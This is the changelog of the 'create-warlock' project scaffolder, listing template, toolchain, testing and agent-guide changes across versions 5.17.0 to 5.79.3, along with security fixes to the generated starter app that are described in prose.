# Changelog — create-warlock

All notable changes to `create-warlock` are documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/). `@warlock.js/*` packages are released in lockstep — every package shares the same version number, so a version below may list only the changes that affected this package.

## 5.79.3

### Changed

- New projects start with `@mongez/react-form` 4.1.1, `@mongez/localization` 3.6.1, `@mongez/http` 3.5.3 and `@mongez/agent-kit` 1.4.1. The submit button stays disabled and shows that it is busy for the whole submit.

## 5.79.1 - 2026-12-28

### Changed

- The starter's contact and language rules live in their features: `src/app/contact/schema/contact.schema.ts` and `src/app/locale/schema/locale.schema.ts`. The page and the server import the same file, and `src/shared` keeps only `locales.ts`. Existing projects are not touched.
- The scaffolder reads and writes files through `fs.sync` from `@warlock.js/fs`.

### Fixed

- API-only projects no longer contain an empty `src/shared` folder.
- The standalone lockfile supplies `fs.sync`. Running a script inside the package keeps the local workspace links.
- The formatter checks both UI kits. New web projects keep the build check in error mode and allow 175kb of JavaScript with shadcn or 200kb with Mantine to accommodate generated forms.

## 5.77.0 - 2026-12-23

### Changed

- The starter app reads and writes through repositories: services and controllers no longer call models, and `code-standards` and `AGENTS.md` state the rule.

## 5.73.0 - 2026-12-16

### Changed

- The generated agent guide points to the root skills and explains how to review customized skills after a framework update.
- Generated agent guides now pair `services/*.service.ts` and `schema/*.schema.ts` with matching `Service` and `Schema` exports. Standalone helpers and constants use `utils/*.util.ts`.
- New module tests go in `src/app/<module>/tests/`. A `*.unit.spec.ts` runs without app setup and a plain `*.test.ts` runs as integration. Existing files and Vitest settings stay in place.

### Security

- New MongoDB projects use `mongodb@~7.9.1`. The scaffolder now requires `cross-spawn@^7.1.2`. Existing projects keep their driver range.

## 5.72.0 - 2026-12-15

### Changed

- Generated Web project instructions and `web-code-standards` now cover request memoization, query and loader optimization, cache safety, hydration choices and before-and-after checks. API-only projects continue to omit Web guidance.

## 5.68.0 - 2026-12-09

### Changed

- The final success note of `create-warlock` prints `https://warlockjs.dev` as the docs address, and the starter app's links, README and `AGENTS.md` point at the new documentation site.

## 5.66.0 - 2026-11-29

### Added

- New apps ship `src/config/pageCache.ts`, which names the page cache deployment from `PAGE_CACHE_NAMESPACE` (else `<APP_NAME>-<NODE_ENV>`), and `.env.example` lists `PAGE_CACHE_NAMESPACE`, so cached pages work on Redis out of the box. API-only scaffolds leave both out.

## 5.65.0 - 2026-11-26

### Added

- `format:file` script in new apps: `npm run format:file -- <paths>` formats only the files you name, while `format` and `format:check` keep covering `./src`.
- The starter's design-system scenes now drive `/dev/components`, and the components page also answers when `WARLOCK_E2E=1`.
- The starter's `.env.example` explains `.env.e2e`, which `warlock e2e` reads.
- New apps declare their site in `grimoire/apps/default`, an `accounts` feature (sign-in, password reset, posts, users, uploads) and a design-system `language` flow, with tests that prove each criterion, so a fresh app's `warlock grimoire check --all` reports no errors or warnings.

### Changed

- The starter's cache config falls back to the in-memory driver in an end-to-end or test run when `CACHE_DRIVER` is unset.
- The contact feature's folders now include its home-page UI, so a contact task may edit it.
- Starter source files carry a header sentence, and the contact form has tests proving its criteria.
- The shadcn design-system components use logical Tailwind classes, so a scaffold passes its own `logical-css` rule.
- The starter's root comment now says the whole document is hydrated; the scaffold `AGENTS.md` covers the multi-site components page path, `format:file`, `.env.e2e` and the scry-first guidance.
- The unused starter files `src/app/users/services/get-users.service.ts` and `login-social.ts` are gone; the users list goes through `listUsersService`.
- The database config comments no longer mention a shared test server: each worker's server serves the API and the pages from the worker's own database.

### Fixed

- pnpm 11+ scaffolds with the `queue` (or `bull-board`) feature no longer fail the install on `msgpackr-extract`; it is approved in every pnpm layout.
- A scaffold step that did not succeed (template copy, install, features, git, secret keys, cache warm-up) is printed with a failure mark instead of a check mark.
- The starter contact form says "Could not reach the server. Check your connection and send the message again." when the request never reaches the server, instead of the browser's own error text.

## 5.64.0 - 2026-11-23

### Added

- New apps start with a `grimoire/` folder: `settings.md` (languages `en` and `ar`, screenshots for changed flows, the four code rules), a `design-system` feature (direction, components and error messages flows) and a `contact` feature that describes the starter contact form, with its cases and acceptance criteria.
- New apps run the guard on every pull request (`.github/workflows/grimoire-guard.yml`, full history, base and commit range) and as a Claude Code `Stop` hook (`.claude/settings.json`: `npx warlock grimoire guard --hook`).
- The `AGENTS.md` "Drift controls" section tells agents to run the guard before they stop, never edit a `Locked:` test, name protected areas in `Touches:`, avoid `.only` and `.skip`, name the task in every commit, and follow the code rules with their `grimoire-allow` escape comment.
- The `git-workflow` skill asks for a task id (`T-12`) in every commit message, and lists the guard among the CI gates.
- The starter has a development-only components page (`/dev/components`, "not found" in production) that renders its form controls and headings in each language, and `e2e/shows.e2e.ts` with `@shows` scenes for the contact form (success, invalid input, server unreachable, server error) and the direction of its inputs.
- The starter's `AGENTS.md` explains the design-system feature, `@shows` scenes and approvals.
- The starter's `.gitignore` ignores `/grimoire/screenshots/captured/`.

### Changed

- The starter's database config describes the test servers: the request helpers use a server per Vitest worker for API routes, the web starter's `src/test-global-setup.ts` server serves the pages and reads worker 1's database; set `WARLOCK_TEST_DATABASES` to the number of test databases so `recommendedTestWorkers()` never starts more workers than databases.
- The project map paragraph of the starter `AGENTS.md` tells agents to search first (`scry --search "<the whole request>"`), then run `--impact` on the top hit and read the `changes with` lines, and to use grep only for literal text.

### Fixed

- The starter's `contact` and `design-system` features name the web app (`apps: [default]`), so their page steps match the starter's pages instead of reporting `GR2002`.
- The starter's brand link has no `aria-label` that hid its visible text (the accessibility check reported a label and content name mismatch).
- The starter's home page styles use logical properties (`padding-inline-start`, `inset-inline-end`, `border-inline-start`), so the page lays out correctly in right-to-left languages; the two places that must stay physical carry a `grimoire-allow` comment.

## 5.63.0 - 2026-11-22

### Fixed

- The scaffolded user migration gives `role` the text default `'user'` (`.defaultString("user")`). It used `.default("user")`, which PostgreSQL reads as `CURRENT_USER`, so new users got the database role name as their `role`. Apps scaffolded on PostgreSQL earlier should change that line and fix the column default.

### Documentation

- The scaffolded database configs explain that the shared test HTTP server reads worker 1's database (`<name>_test_1`) and point to `createTestHttpServer()` for tests in other workers.

## 5.55.0 - 2026-11-17

### Added

- New apps include Grimoire (experimental): the `@warlock.js/grimoire` dependency, `registerGrimoireCommands()` in `warlock.config.ts`, the generated-file lines in `.gitignore`, a Grimoire panel in the devtools config and a project map section in the agent guide. Grimoire is also offered as a feature in the picker and in `--features`.

### Changed

- The git step's spinner reads "Initializing git repository" while it runs, and "Git repository initialized!" when it finishes.

## 5.54.0 - 2026-11-16

### Added

- The feature picker and `--features` offer `process` (Tooling): it runs `warlock add process`, which installs `@warlock.js/process` and creates the supervisor config, the recovery and shutdown hooks and the development process panel.

### Changed

- The generated app sets the safe values that 6.0 makes the defaults: `http.multipart.routes: "declared"` (the starter's file-taking routes, `POST /users`, `POST /posts` and `PUT /posts/:id`, are marked `uploads: true`), `loginThrottleMiddleware({ emailLock: "pair" })`, and commented notes for passkey `userVerification: "required"`, JWT secrets of at least 32 bytes and `format: "jsonl"` JSON file logs.
- The generated `http.ts` recommends the proxy's IP addresses or CIDR blocks (or `http.realIpHeader`) for `trustProxy` instead of `true`.
- The generated `User` model sets `guarded = ["role"]`, so mass assignment never writes `role`; promote an account with `forceMerge()` / `forceCreate()`.
- The generated PostgreSQL config sets `statement_timeout: 30_000` on the pool, so a runaway query cannot hold a connection forever.
- Raised the `@mongez` dependency ranges to the 2026-11-16 releases (localization 3.6.0, react-form 4.1.0, copper 2.1.4, reinforcements 4.1.0, supportive-is 3.0.1, agent-kit 1.4.0).

### Fixed

- The generated users list and lookup no longer filter on a `status` column the `User` model does not have: the repository config drops `isActiveColumn`/`isActiveValue` and the services use `listCached` and `firstCached`.

### Upgrading

- Scaffolded apps pin `@mongez/localization` 3.6.0 and `@mongez/react-form` 4.1.0 (the design-system templates too). Default control ids inside a form are now `<formId>-<name>` and a `<Form>` posts natively by default.

## 5.53.0 - 2026-11-11

### Upgrading

- These are template changes: apps created before this release keep their files. To adopt them, copy the settings from a freshly generated app: lower `fileUploadLimit`, set `cors.origin` from `CORS_ORIGINS`, switch `src/config/auth.ts` to `accessToken` / `refreshToken` with a finite `expiresIn` and `hashTokensAtRest: true`, set `http.multipart.routes`, add `.env.*` and `!.env.example` to `.gitignore`, and add an `agentKit.pick` list to `package.json`.
- Apps generated from earlier templates should review their password-reset code: it generated codes with `Math.random`, stored them in plain text and never counted wrong attempts. They should also check that their example `users` and `posts` routes are not open to every signed-in user.
- In a new app, frontends must renew access tokens through `POST /auth/refresh-token` before they expire after one hour.

### Security

- New apps cap one uploaded file at 10 MB (`fileUploadLimit: 10 * 1024 * 1024` in `src/config/http.ts`). The starter allowed 12 GB per file, and every file part is held in memory before route middleware (including auth) runs, so one large upload to any route could exhaust the server's memory. The config comment shows how to raise it.
- New apps set `http.multipart.routes: "all"` explicitly in `src/config/http.ts`, so a production boot no longer warns that the option is unset. The comment explains how to switch to `"declared"` and mark the starter's upload routes with `uploads: true`; the template keeps `"all"` because page actions cannot declare `uploads` yet.
- New apps allow cross-origin browser calls only from the origins listed in `CORS_ORIGINS` (comma-separated in `.env`; empty means same origin only) instead of `origin: "*"`.
- New apps issue 1-hour access tokens and 7-day rotating refresh tokens (`accessToken` / `refreshToken` in `src/config/auth.ts`) instead of 100-year access tokens with refresh disabled, store only a SHA-256 digest of each token (`hashTokensAtRest: true`), and use the current config keys instead of the deprecated `auth.jwt` block (no more deprecation warning at boot). Login returns `tokens.refreshToken`; `POST /auth/refresh-token` renews the pair; `POST /auth/logout` accepts `refreshToken` and then ends only that session.
- The starter's password reset is rebuilt: codes come from `node:crypto` (`randomInt`) instead of `Math.random`, only a keyed HMAC of the code is stored (column `codeHash`), every check counts an attempt atomically and the code stops working after 5 wrong tries, `POST /auth/reset-password` is throttled per email as well as per IP, and every rejected code (unknown email, wrong, expired, used, out of attempts) gets the same answer. `POST /auth/forgot-password` answers the same way, without waiting for the account lookup, for registered and unknown emails (the lookup, the code and its delivery run after the response; a failure there is logged), and creates a code for real accounts (it used to answer 404 for everyone because it looked users up through an "active" filter on a column the starter `User` model does not have). Delivery of the code is left to the app: wire it in `src/app/auth/services/forgot-password.service.ts`.
- The example modules check access: `GET` / `POST /users` require a user whose new `role` field is `"admin"` (`adminMiddleware` in `src/app/auth/middleware/admin.middleware.ts`), and `PUT /posts/:id` is refused with 403 unless the signed-in user wrote the post or is an admin; the new image is stored only after that check, so a refused update leaves no file behind. Any signed-in user used to be able to list every account's email, create accounts and overwrite any post.
- The generated `.gitignore` ignores every env file (`.env` and `.env.*`) except `.env.example`, so `.env.production`, `.env.shared` and the JWT secrets `warlock jwt.generate` may write there are not committed.
- New apps sync coding-agent skills only from their own `@warlock.js/*` and `@mongez/*` dependencies: the scaffold writes an `agentKit.pick` allowlist into `package.json`. Every install used to copy the `skills/` folder of every package in `node_modules`, transitive ones included, into the agent's skills folder.
- The scaffold's `pnpm-workspace.yaml` exclusion from the release-age cooldown (`minimumReleaseAgeExclude: ['@warlock.js/*']`) is removed once the scaffold's own installs finish, so later installs in the app wait out the cooldown for framework releases too.
- The scaffolder runs the project's `warlock` binary with `npx --no`, and its printed hints do the same, so a missing local binary fails instead of downloading and running the unrelated `warlock` package from the registry.

### Changed

- New apps compress JSON and HTML responses (`compression: true` in `src/config/http.ts`; set `false` behind a compressing proxy).
- New apps print one console line per request in production (`new ConsoleLog({ minLevel: "info" })` in `src/config/log.ts`) instead of every debug phase line.
- New apps bound both in-memory caches at 10,000 entries (`maxSize: 10_000` in `src/config/cache.ts`), evicting the least recently used.
- `create-warlock` no longer installs `rimraf` and `@mongez/reinforcements`, which it never used.

## 5.51.0 - 2026-11-11

### Fixed

- A "no database" scaffold no longer ships the model-backed `users`, `auth` and `posts` modules, `src/config/auth.ts`, the `@warlock.js/auth` dependency and typings augmentation, the `DB_*` and JWT entries in `.env` and `.env.example`, or the migrate, seed and JWT scripts. The generated app has no dangling imports and boots without a database.

## 5.46.0 - 2026-11-06

### Changed

- The starter's `src/config/storage.ts` reads the storage driver from `STORAGE_DRIVER` (default `local`) and the R2 key prefix from `R2_PREFIX`, which defaults to the app's name (`APP_NAME`). The driver and prefix were fixed to `local` and `warlock.js`, so every scaffolded app sharing one R2 bucket wrote to the same prefix. `.env.example` documents both keys. Projects scaffolded before this release keep their hard-coded prefix until they set `R2_PREFIX=warlock.js`.

### Fixed

- A fresh scaffold with the Testing feature no longer crashes npm install. The starter pins `vitest` 5.0.5, and the feature added `@vitest/coverage-v8` as a caret range that resolved to 5.1.0. The starter and the feature now pin the same exact version.
- The starter pins `@mongez/localization` at 3.5.1 (was `^3.5.1`), the version the Web feature's `@mongez/react-localization` requires as an exact peer.

## 5.41.0 - 2026-10-29

### Added

- `--ui=<shadcn|mantine|none>` chooses the UI kit of a web app. `--ui=mantine` (or `--features=mantine`) scaffolds the Mantine kit without Tailwind; `shadcn` stays the default for `--stack=web`. The interactive stack menu gains a "Full-stack web with Mantine" entry, and Customize lists Mantine among the rendering features. The two kits exclude each other: `shadcn` with `mantine`, or `--ui` with a conflicting feature, fails before any file is written.

## 5.40.1 - 2026-10-29

### Fixed

- `create-warlock --stack=web` (and any scaffold that selects `web`, `tailwind`, `shadcn`, `design-system` or `sitemap`) failed in the feature step with `Failed to load warlock.config.ts: Cannot find package '@warlock.js/web'`, leaving no feature installed. The web starter's `warlock.config.ts` imports the web connector, but `@warlock.js/web` was only added to `package.json` by the first `warlock add`, which could not start without it. The package is now part of the project's first install, at the same version as the other `@warlock.js` packages.
- `npm run typecheck:scaffold` can now scaffold the web stack (`-- --stack=web`), and the CI "Fresh scaffold typechecks" job runs it for both stacks.
- The design-system files copied into a web app failed the app's own Oxlint config (`curly`, and `react(immutability)` on ref writes), so `warlock dev` reported 13 lint errors in `src/web/design-system/`. They now pass, and a spec lints the template with the scaffolded config.

## 5.40.0 - 2026-10-29

### Changed

- The `AGENTS.md` of a new project now has an "Upgrading Warlock.js" section: read `npx warlock release-notes --from <current version>` (bundled in `@warlock.js/core`, so it works offline), run `npx warlock update`, follow each release's upgrade notes, then run `npx warlock check` until it passes. It also explains that a package with several skills arrives as one grouped skill, a router `SKILL.md` listing its topics with one file per topic to open on demand.

### Fixed

- A project scaffolded without the web feature no longer fails its first `tsc` with `Cannot find module '@warlock.js/web'`. The starter's `src/config/web.ts` imports a type from `@warlock.js/web`, so it is now only kept in projects that install web; API-only projects no longer get it, and `warlock add sitemap` creates it when needed.

## 5.39.0 - 2026-10-26

### Fixed

- `npm install` in a fresh scaffold no longer crashes on npm 10.9 (the npm bundled with Node 22) with `Cannot read properties of null (reading 'edgesOut')`: the template pins Vitest 5.0.5, because the Vitest releases before it trip that npm bug on their own. The `edgesOut` hint stays as a last resort.

## 5.38.0 - 2026-10-25

### Added

- The web template ships `src/web/forbidden.page.tsx` and `forbidden.setup.ts` (styled by `forbidden.css`, imported from `app.css`): the page a 401/403 on a page route renders instead of raw JSON. The template README and the `web-code-standards` skill describe it.
- The starter ships `src/config/web.ts` with `moduleBoundary: "error"`, so browser code importing a server-only module file fails the client build in new apps (the framework default for existing apps is `"warn"`).

### Changed

- The generated testing guidance and code standards use the `*.unit.spec.ts` / `*.unit.test.ts` convention for unit specs (the `test` feature's `unit` and `integration` Vitest projects pick files by that infix).
- The starter boots the test framework once per Vitest worker: `src/config/tests.ts` sets `lifetime: "worker"` and `resetDatabase: true` (`WARLOCK_TEST_LIFETIME=file` switches back), and `src/config/database.ts` (and the PostgreSQL variant) uses one database per Vitest worker, `<DB_NAME>_test_<worker id>`. With `--features=test` the generated unit project fails a spec that imports a connector or boots the app, and the integration project runs with `isolate: false`. The PostgreSQL variant needs those databases created and migrated first.
- The template's `testing-strategy` skill describes the per-file reset, the `setupTest({ lifetime: "file" })` opt-out, the unit-project guard, `WL9024`, the boot profile and Vitest 5's `clearMocks` default.
- The starter app keeps translations in JSON: `app/auth/utils/locales.json` and `app/shared/utils/locales/{validation,http,attributes}.json` replace the two `utils/locales.ts` files, and `docs/new-module.md` describes `locales.json` and `locales/<feature>.json`.
- The template's `module-boundaries`, `code-standards` and `web-code-standards` skills describe small exported types co-located in `*.service.ts`, optional barrels (and the opt-in `WL9023` lint), the browser-safe surface of an app module and the `*.client.ts(x)` boundary.

## 5.37.1 - 2026-10-24

### Changed

- The template's `testing-strategy` skill describes `WARLOCK_TEST_LIFETIME=worker`, `resetDatabase` and `workerDatabaseName()` for the generated test setup.

## 5.36.0 - 2026-10-22

### Changed

- The template pins Vitest 5.0.3. Selecting the test feature generates the runner against Vitest 5's `TestRunner`, and a web project declares Vite 8 and `@vitejs/plugin-react` 6. The generator's own dev dependencies use `@types/node` 22, the minimum Vitest 5 supports.

## 5.35.0 - 2026-10-21

### Fixed

- Keep the existing-Tailwind design controls label within narrow terminal rows and supply the ResizeObserver test adapter needed by Radix form inputs in jsdom, and complete async submission fixtures before resubmitting. Pin matching React and React DOM test dependencies for standalone runs.

### Added

- New projects configure gzip client budgets of 150kb JavaScript and 50kb CSS, enforced by `warlock build`.
- Web starter home-page browser spec with accessibility, overflow and screenshot checks at phone and desktop widths; omitted from API-only projects.
- Pin the template's Vitest to 4.1.10 for awaited worker cleanup support. Selecting the test feature uses core's unit/integration projects generator, including quota-aware worker sizing and the cleanup runner, while preserving existing configs.
- Update the testing-strategy project skill and scaffolding docs with matching file conventions, cheap unit configuration, opt-in worker lifetime/reset hooks, setup profiling and an affected-tests plus integration release gate with full suites nightly.
- Full-stack and Tailwind + shadcn selections include fourteen accessible app-owned form controls, separate behavior hooks and props types, and exact UI dependency pins. The optional template and add-command payload share an integrity contract.
- Template web standards name the shared controls and their direct web-alias imports; template verification includes the optional sources.

### Changed

- Add a state ownership rule to the web code standards skill: loader data is server truth, and shared client state lives in named store modules.
- Teach the project API design skill to use typed domain errors, bounded list endpoints and response-schema contract assertions. The starter formatter preserves explicitly safe `AppError` messages and details through its native typed context.

## 5.34.3 - 2026-10-20

### Fixed

- Declare response schemas for every starter controller, including authentication and the API home page.

- Keep the public UUID integrity assertion independent of formatter line breaks while checking the complete schema default callback.
- Align project skills with real handler signatures, resource source-key tuples, public UUIDs, response schemas, idempotency headers, and the canonical JSON error envelope. Keep discovery descriptions within 450 characters and resolve cross-skill references by name.
- Extract contact locale and form-control behavior into feature hooks and separate components with dedicated props types; preserve form interactions and consume normalized validation details.

### Changed

- New app models expose a separate public UUID; sample post updates and user filters resolve public IDs, and user lists return the documented pagination envelope.
- Enable non-type-aware Oxlint rules for explicit any, braces, member accessibility, and console usage in both scaffold toolchain copies.

- Strengthen the web code standards skill with single-responsibility components, Mongez React Form validation, accessible custom controls, and explicit UI kit selection; consolidate setup-file guidance and correct typed-route advice.
- The agent skill now exports as `create-warlock`; package discovery descriptions stay within 450 characters.

## 5.34.1 - 2026-10-19

### Changed

- Document setup-file ownership in the Web starter and its code standards; retain metadata in `config.metadata` and cover UI/setup pairs in template integrity specs.

## 5.34.0 - 2026-10-19

### Removed

- **BREAKING** Remove the ESLint/Prettier scaffold, prompt, configs, dependencies and TypeScript 6.0.3 compatibility pin. `--lint eslint` fails before scaffolding and names 5.34.0 and the Oxlint/Oxfmt default. Remove Prettier compatibility scripts and validation paths.

### Changed

- **BREAKING** Enable Oxlint `correctness: error` in the only app template. Move the footer's year calculation outside render to satisfy its purity check. Standalone specs use locally declared, pinned Oxlint/Oxfmt tools.

### Upgrading

- Omit `--lint` or pass `--lint=oxc`. Existing apps use `npx warlock upgrade --from 5.33 --to 5.34.0`; review custom-rule findings and additional correctness diagnostics before committing.

## 5.33.0 - 2026-10-19

### Changed

- Label the explicit ESLint/Prettier prompt choice, flag help and docs as deprecated; retain TypeScript 6.0.3 compatibility and explicitly enable its dev-server checker. Package development scripts use root Oxlint/Oxfmt, and the template formatting gate defaults to Oxfmt. Oxc scripts explicitly select `.oxfmtignore`.

### Deprecated

- `--lint=eslint` prints a clear removal warning for 5.34.0, recommends `--lint=oxc` and names the existing-app migration command. Explicit Prettier compatibility scripts also warn.

## 5.32.0 - 2026-10-18

### Changed

- **BREAKING:** the default scaffold toolchain is now Oxlint + Oxfmt (`--lint=oxc`) with TypeScript 7.0.2. Explicit `--lint=eslint` retains ESLint + Prettier with TypeScript 6.0.3 so npm, pnpm and yarn can satisfy typescript-eslint's peer range. The wizard, help and headless defaults agree.
- ESLint selection prints one compatibility notice explaining the TypeScript 6.0.3 pin and planned deprecation in 5.33 / removal in 5.34. The scaffold gate accepts `--lint` and `--pm` to verify both toolchains with npm, pnpm or yarn; CI exercises Oxc by default.
- Replace the Prettier import organizer with `@ianvs/prettier-plugin-sort-imports` so import sorting works with TypeScript 7. Keep built-ins, packages, internal aliases and relative imports in one block, with separate type imports; align Oxfmt’s internal-alias groups with the same template source. Formatters retain unused imports; ESLint or Oxlint reports them.
- **BREAKING:** scaffold the default Oxlint/Oxfmt mode with TypeScript 7.0.2 using the native `tsc` command, supported tsconfig options and explicit Node types. Existing apps must remove `baseUrl`, rebase `paths`, and replace classic Node module resolution.
- Document the optional ESLint parser's dependence on the removed JavaScript compiler API; keep its compiler isolated in the monorepo's development tooling so ESLint specs remain executable while the default scaffold uses TS7.

### Upgrading

- Omit `--lint` for Oxlint + Oxfmt and TypeScript 7.0.2. Pass `--lint=eslint` explicitly to retain ESLint + Prettier on TypeScript 6.0.3. Existing apps keep their chosen tools; both modes use relative `paths`, no `baseUrl` and bundler module resolution.

## 5.31.0 - 2026-10-18

### Added

- The starter's `src/config/tests.ts` documents the test fakes that are on by default and how to opt out (`fakes: false`, or per fake such as `{ cache: false }`).
- The generated `AGENTS.md` and the `code-standards` / `security-baseline` skills tell coding agents to run `npx warlock check`, which reports unvalidated `request.all()` input, unguarded mutating routes, unsafe redirects, sensitive values in logs and unbounded regexes on input with a `WL` code, in both `--lint=eslint` and `--lint=oxc` projects.
- The scaffold's sign-in and password-recovery routes, contact form and locale switch are marked `public: true`; `/auth/login` uses `loginThrottleMiddleware()`, `/auth/forgot-password` `tokenIssueThrottleMiddleware()`, `/auth/reset-password` `tokenConsumeThrottleMiddleware()`, and `/auth/refresh-token` a 30-per-minute route limit. The user list validates its query (`page`, `limit`, `id`, `name`, `email`) and passes `request.validated()` to the repository.
- Opt-in `--lint=oxc` / `--lint oxc` flag and custom-wizard prompt install pinned Oxlint 1.88.0/Oxfmt 0.73.0, matching lint/style configs and the Oxlint development health checker. ESLint/Prettier remain the default. Both choices include non-mutating `lint:check` and `format:check` scripts. Oxc projects configure and recommend the official VS Code extension for format-on-save and lint fixes; default projects retain their Prettier/ESLint editor settings. Help and headless diagnostics include `--lint`.
- Custom-mode optional features now use paged sections with selected counts and a select-all action per section. The decisions overview previews the selected feature/AI count and keys.

### Changed

- **BREAKING:** Node.js 22.15 or newer is required, both in `engines` and in the scaffolder's own startup check (which used to accept Node 20), matching what the `warlock` CLI needs. In an existing app, `warlock upgrade --from 5.30 --to 5.31.0` raises `engines.node`, `.nvmrc` and `.node-version` (codemod `node-22-15`).
- `--lint=oxc` projects sort imports on `format`: the generated `.oxfmtrc.json` sets `"sortImports": { "newlinesBetween": false }`, keeping imports in one block as `prettier-plugin-organize-imports` does in the ESLint toolchain. Oxfmt does not remove unused imports; Oxlint reports them.

### Fixed

- Scaffolder source formatting and tests use the workspace Oxfmt configuration, including standalone installs; template formatting continues to use each generated app toolchain.
- Group feature selection preserves explicit unticks when selecting the remaining group, and returns the category cursor to the group last edited.
- The project-ready summary wraps feature lists and next steps to the terminal width, measures visible emoji width, and uses a plain list on narrow terminals. Piped output uses an 80-column fallback. Wrapped values align under their labels, and the summary retains its label, command and link styling.
- On terminals narrower than 50 columns the project-ready heading keeps its bold green styling, as in the boxed layout.
- The ESLint-toolchain `lint`, `format` and `tsc` scripts call the local `eslint`, `prettier` and `tsc` binaries instead of `npx`, matching `lint:check`/`format:check` and the Oxc scripts. `format` now quotes its glob, so Prettier formats nested files under `src/` rather than relying on the shell's expansion.
- The starter's `AGENTS.md` ends with a `## This app (generated)` section whose `warlock:generated` markers `warlock dev` (and `warlock agents-md --write`) fills with the app's modules, routes, models, installed skills and verify commands.
- Opt-in `--lint=oxc` / `--lint oxc` flag and custom-wizard prompt install pinned Oxlint 1.88.0/Oxfmt 0.73.0, matching lint/style configs and the Oxlint development health checker. ESLint/Prettier remain the default. Both choices include non-mutating `lint:check` and `format:check` scripts. Oxc projects configure and recommend the official VS Code extension for format-on-save and lint fixes; default projects retain their Prettier/ESLint editor settings. Help and headless diagnostics include `--lint`.
- Custom-mode optional features now use paged sections with selected counts and a select-all action per section. The decisions overview previews the selected feature/AI count and keys.

## 5.30.0 - 2026-10-16

### Fixed

- New apps get the viewport tag from `<Head />` (`@warlock.js/web` 5.30.0), so phones lay pages out at device width and responsive CSS applies; the scaffolded `src/web/root.tsx` says so and does not hand-write a second one.
- **pnpm before 10.5 could not install a new app** (`ERROR packages field missing or empty`): pnpm 7–9 and 10.0–10.4 reject the settings-only `pnpm-workspace.yaml`. The scaffold now reads `pnpm --version` and writes approvals where that version reads them: no workspace file and `pnpm.onlyBuiltDependencies` in `package.json` before 10.5; the workspace file plus `onlyBuiltDependencies` on 10.5–10.25 (which ignore `allowBuilds`); the unchanged `allowBuilds` file on 10.26+, 11 and 12. It does not add `packages: ["."]`, which fails every later `pnpm add` on those versions (`ERR_PNPM_ADDING_TO_ROOT`). Feature approvals (sharp) follow the same rule; apps inside an existing workspace still get neither.
- **The feature multiselect no longer prints stacked copies of itself** in a short or narrow terminal: the 22-option list pages to the terminal's height, and each row's hint is shortened to fit one line (a wrapped row made clack redraw below the previous frame). The AI and agent-target multiselects use the same sizing. `@clack/prompts` is now `^0.8.2`, the first version whose multiselect pages.

### Changed

- Selecting notifications scaffolds the smaller, convention-following `src/app/notifications` module that `warlock add notifications` now writes (see `@warlock.js/core`).

## 5.29.0 - 2026-10-01

### Changed

- Skills refer to other topics by name instead of file paths, so cross-references keep working after `agent-kit` copies them into an app.

## 5.28.0 - 2026-10-01

### Fixed

- New apps: a failed AI-skills sync during install now prints a warning with the fix (the `skills:sync` script) instead of a silent `skills-sync-skipped`.
- New apps: `AGENTS.md` describes the app as full-stack (APIs plus `src/web/**` pages) and points agents to the `warlock-js-web` skill.

## 5.27.0 - 2026-10-01

### Changed

- Generated apps depend on `@mongez/supportive-is` ^3.0.0 (type-predicate checkers).

## 5.26.0 - 2026-09-30

### Fixed

- The generated `src/config/app.ts` falls back to `Warlock` as the app name when `APP_NAME` is unset (it said `Mongez`). New apps still get their project name in `.env`.

## 5.25.0 - 2026-09-28

### Changed

- The generated app's README is rewritten for the current template: `dev` / `build` / `start`, migrations, generators, the web stack vs API-only, `warlock add`, tests and the AI agent skills.
- The generated database config explains `autoGenerateId` and when to turn it off for an existing `_id`-only MongoDB.
- **Removed broken template scripts:** `gen.v` (called a command that doesn't exist), `gen.md` (duplicate of `gen.m`), `serve` (POSIX-only `nohup`, and tied to one package manager) and `lf` (needed `dos2unix`). Use `npm run build && npm run start` instead of `serve`.

### Fixed

- `docs/new-module.md` in the generated app named `warlock create.module`; it is `warlock generate.module`.

## 5.23.0 - 2026-09-25

### Fixed

- Scaffolding inside an existing pnpm workspace no longer writes a nested `pnpm-workspace.yaml`; a standalone app still gets one.
- Postgres apps get their own database defaults in `.env` and `.env.example` (MongoDB keeps `DB_AUTH` and port 27017).
- The `gen.*` scripts use the registered `warlock generate.<x>` commands.
- `minimumReleaseAgeExclude` covers `@warlock.js/*` by pattern, so a freshly published family installs without listing versions or unused packages.

### Changed

- Template schemas and models drop redundant `.required()` and non-load-bearing `satisfies`, matching the framework skills.

## 5.20.0 - 2026-09-24

### Changed

- Added a package-level skill index and clearer discovery descriptions for grouped agent guidance.
- Web starter loaders use named functions and public loader-context types while retaining inferred return types in paired setup modules.

## 5.19.1 - 2026-09-24

### Changed

- The default interactive scaffold flow now asks for a database after the API-only/full-stack choice unless `--db` or `--no-db` already answered it; the same selector includes **None** for a database-free app. Customize's AI multiselect now offers **None** last, treats it alone like an empty selection, and asks again when it is combined with an AI provider or capability.

## 5.19.0 - 2026-09-23

### Changed

- Refined package skill-discovery descriptions and regenerated the llms projections.
- The default Web starter now keeps root, page, and not-found server exports in
  paired `*.setup.ts` modules. Components remain presentation-only and import
  the home loader type-only, while the setup module retains the universal
  localization `register()` projection.
- PNPM image scaffolds approve only Sharp's required native build in the
  generated `pnpm-workspace.yaml` before installing the selected feature. An
  existing explicit denial is preserved. If selected feature dependencies fail
  to install, JWT generation is reported as skipped instead of retrying through
  the package manager.

## 5.17.0 - 2026-09-21

### Changed

- Web scaffold pages use the 5.17 `config` export with `PageConfig`, keeping loaders and components as separate exports. New apps depend on `@mongez/localization:^3.5.0` for scoped route translations.
- New Web scaffolds set `strictMode: true` in `src/web/root.tsx`'s `RootConfig`, so the hydrated page, layout, and navigation tree receives React's development Strict Mode checks. Existing applications keep the framework default of `false` until they opt in.
- The CLI's source formatting check is part of `test`. Interactive project naming and preset selection preserve the entered name when Customize advances to package-manager selection.

### Security

- **BREAKING:** the scaffolded `GET /uploads/*` route resized images to any `?w=&h=` a client sent. This was a denial-of-service vector, because every new size forced a full decode and resize and nothing was cached. The route also resolved the path without a containment check. The generated `src/app/uploads/controllers/fetch-uploaded-file.controller.ts` is gone. `src/app/uploads/routes.ts` now mounts core's `uploadedFileController`, which keeps the request inside the storage root and only renders the named variants the app declares. `?w=` and `?h=` now return 400. **Existing projects should apply the same change:**

  ```diff
  // src/app/uploads/routes.ts
  - import { router } from "@warlock.js/core";
  - import { fetchUploadedFileController } from "./controllers/fetch-uploaded-file.controller";
  -
  - router.get("/uploads/*", fetchUploadedFileController);
  + import { router, uploadedFileController } from "@warlock.js/core";
  +
  + router.get("/uploads/*", uploadedFileController);
  ```

